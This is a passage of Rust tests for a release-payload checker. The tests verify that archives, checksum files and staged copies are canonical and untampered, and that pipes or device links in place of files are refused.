            for (index, entry) in files(Arch::Arm64).iter().enumerate() {
                let mut header = tar::Header::new_ustar();
                header.set_size(entry.bytes.len() as u64);
                header.set_entry_type(tar::EntryType::Regular);
                header.set_mode(entry.mode.bits());
                header.set_gid(0);
                header.set_uid(uid);
                header.set_mtime(if index == 3 { mtime } else { TIME });
                tar.append_data(&mut header, entry.name, entry.bytes.as_slice())
                    .expect("entry");
            }
            let bytes = tar
                .into_inner()
                .and_then(flate2::write::GzEncoder::finish)
                .expect("archive");
            let [amd64, _] = written();
            let (_dir, out, plan) = payload([amd64, bytes]);
            let refused = checked(&out, &plan);
            let expected = match (uid, mtime) {
                (0, TIME) => refused.is_ok(),
                (1000, _) => matches!(
                    &refused,
                    Err(Error::ArchiveFileFacts {
                        name: "LICENSE",
                        ..
                    })
                ),
                _ => matches!(&refused, Err(Error::ArchiveNotCanonical { .. })),
            };
            assert!(expected, "{uid} {mtime}: {refused:?}");
        }
    }

    #[test]
    fn the_payload_is_staged_privately_and_a_later_change_of_the_source_does_not_reach_it() {
        use std::os::unix::fs::PermissionsExt as _;
        let (dir, out, plan) = payload(written());
        let staged = dir.path().join("staged");
        stage(&out, &staged).expect("staged");
        let mode = |path: &Path| {
            std::fs::metadata(path)
                .expect("metadata")
                .permissions()
                .mode()
                & 0o777
        };
        assert_eq!(mode(&staged), 0o700);
        let name = Target::Linux(Arch::Amd64).archive(VERSION);
        assert_eq!(mode(&staged.join(&name)), 0o600);
        let before = std::fs::read(staged.join(&name)).expect("copy");
        assert_eq!(before, std::fs::read(out.join(&name)).expect("source"));
        std::fs::write(out.join(&name), b"changed").expect("change");
        assert_eq!(std::fs::read(staged.join(&name)).expect("copy"), before);
        assert!(check(&staged, VERSION, false, PLAN, &plan, None).is_ok());
        // A directory that exists is never staged into.
        let again = stage(&out, &staged);
        assert!(matches!(again, Err(Error::StagingDir { .. })), "{again:?}");
        // A link in the source is refused, and an extra file reaches the copy, whose check
        // refuses it.
        let (dir, out, plan) = payload(written());
        std::os::unix::fs::symlink(out.join(SUMS), out.join("link")).expect("link");
        let linked = stage(&out, &dir.path().join("linked"));
        assert!(
            matches!(linked, Err(Error::PayloadNotFile { .. })),
            "{linked:?}"
        );
        std::fs::remove_file(out.join("link")).expect("unlink");
        std::fs::write(out.join("extra"), b"x").expect("extra");
        let staged = dir.path().join("extra-staged");
        stage(&out, &staged).expect("staged");
        let found = check(&staged, VERSION, false, PLAN, &plan, None).map(drop);
        assert!(
            matches!(found, Err(Error::PayloadFiles { .. })),
            "{found:?}"
        );
    }

    #[test]
    fn the_expected_assets_come_from_the_checked_sums() {
        let archives = written();
        let (_dir, out, _plan) = payload(archives.clone());
        let sums = std::fs::read(out.join(SUMS)).expect("sums");
        let sums_hex = format!("{:x}", Sha256::digest(&sums));
        let image = Digest256::try_from(format!("sha256:{}", "e".repeat(64))).expect("digest");
        let listed = |found: &Expected| -> Vec<(String, String)> {
            found
                .assets()
                .iter()
                .map(|asset| (asset.name.clone(), asset.digest.to_string()))
                .collect()
        };
        let wanted: Vec<(String, String)> = Arch::ALL
            .iter()
            .zip(&archives)
            .map(|(arch, bytes)| {
                let digest = format!("sha256:{:x}", Sha256::digest(bytes));
                (Target::Linux(*arch).archive(VERSION), digest)
            })
            .chain([
                (
                    build::SCRIPT.to_owned(),
                    format!("sha256:{:x}", Sha256::digest(SCRIPT)),
                ),
                (
                    IMAGE_DIGEST.to_owned(),
                    format!("sha256:{:x}", Sha256::digest(LINE)),
                ),
                (SUMS.to_owned(), format!("sha256:{sums_hex}")),
            ])
            .collect();
        let found = expected(&out, VERSION, false, &sums_hex, image.clone()).expect("expected");
        assert_eq!(listed(&found), wanted);
        assert_eq!(found.image(), &image);
        assert_eq!(found.assets().len(), ASSET_COUNT - 2);
        // An archive or the script changed after the check: the digests stay those of the
        // checked sums.
        std::fs::write(
            out.join(Target::Linux(Arch::Arm64).archive(VERSION)),
            b"changed",
        )
        .expect("change");
        std::fs::write(out.join(build::SCRIPT), b"changed").expect("change");
        let found = expected(&out, VERSION, false, &sums_hex, image.clone()).expect("expected");
        assert_eq!(listed(&found), wanted);
        // Sums of other bytes than the build handed on are refused.
        let other = expected(&out, VERSION, false, &"0".repeat(64), image.clone());
        assert!(
            matches!(other, Err(Error::PayloadSumsDigest { .. })),
            "{other:?}"
        );
        // Sums that do not list an archive, with their own digest, are refused.
        let text = String::from_utf8(sums).expect("text");
        let cut: String = text
            .lines()
            .skip(1)
            .map(|line| format!("{line}\n"))
            .collect();
        std::fs::write(out.join(SUMS), &cut).expect("cut");
        let cut_hex = format!("{:x}", Sha256::digest(cut.as_bytes()));
        let found = expected(&out, VERSION, false, &cut_hex, image.clone());
        assert!(
            matches!(found, Err(Error::ExpectedAssets { .. })),
            "{found:?}"
        );
        // Sums that do not list the script or the image digest, or list one twice, with their own
        // digest, are refused.
        let cases = [build::SCRIPT, IMAGE_DIGEST].into_iter().flat_map(|name| {
            let own = text
                .lines()
                .find(|line| line.ends_with(name))
                .expect("the line of the file");
            let without: String = text
                .lines()
                .filter(|line| *line != own)
                .map(|line| format!("{line}\n"))
                .collect();
            [(name, without), (name, format!("{text}{own}\n"))]
        });
        for (name, sums) in cases {
            std::fs::write(out.join(SUMS), &sums).expect("sums");
            let hex = format!("{:x}", Sha256::digest(sums.as_bytes()));
            let found = expected(&out, VERSION, false, &hex, image.clone());
            assert!(
                matches!(&found, Err(Error::ExpectedAssets { detail }) if *detail == format!("SHA256SUMS does not list {name} once")),
                "{found:?}"
            );
        }
    }

    #[test]
    fn a_pipe_or_a_link_to_a_device_in_the_source_is_refused_without_waiting() {
        let (dir, out, _) = payload(written());
        // A pipe with no writer in place of the sums, as a swap after a listing would leave it.
        std::fs::remove_file(out.join(SUMS)).expect("remove");
        let made = std::process::Command::new("mkfifo")
            .arg(out.join(SUMS))
            .status()
            .expect("mkfifo");
        assert!(made.success());
        let staged = dir.path().join("staged");
        let (sender, receiver) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            let _ = sender.send(stage(&out, &staged).map_err(|error| error.to_string()));
        });
        let found = receiver
            .recv_timeout(std::time::Duration::from_secs(5))
            .expect("the copy returns, it does not wait on the pipe");
        assert!(
            matches!(&found, Err(message) if message.contains("SHA256SUMS")),
            "{found:?}"
        );
        // A link to a device is a link, and is not read.
        let (dir, out, _) = payload(written());
        std::fs::remove_file(out.join(SUMS)).expect("remove");
        std::os::unix::fs::symlink("/dev/zero", out.join(SUMS)).expect("link");
        let found = stage(&out, &dir.path().join("staged"));
        assert!(
            matches!(found, Err(Error::PayloadNotFile { .. })),
            "{found:?}"
        );
        // The control: a plain file is read whole.
        assert_eq!(read_file(dir.path(), "plan.json").expect("plan"), PLAN);
    }
}
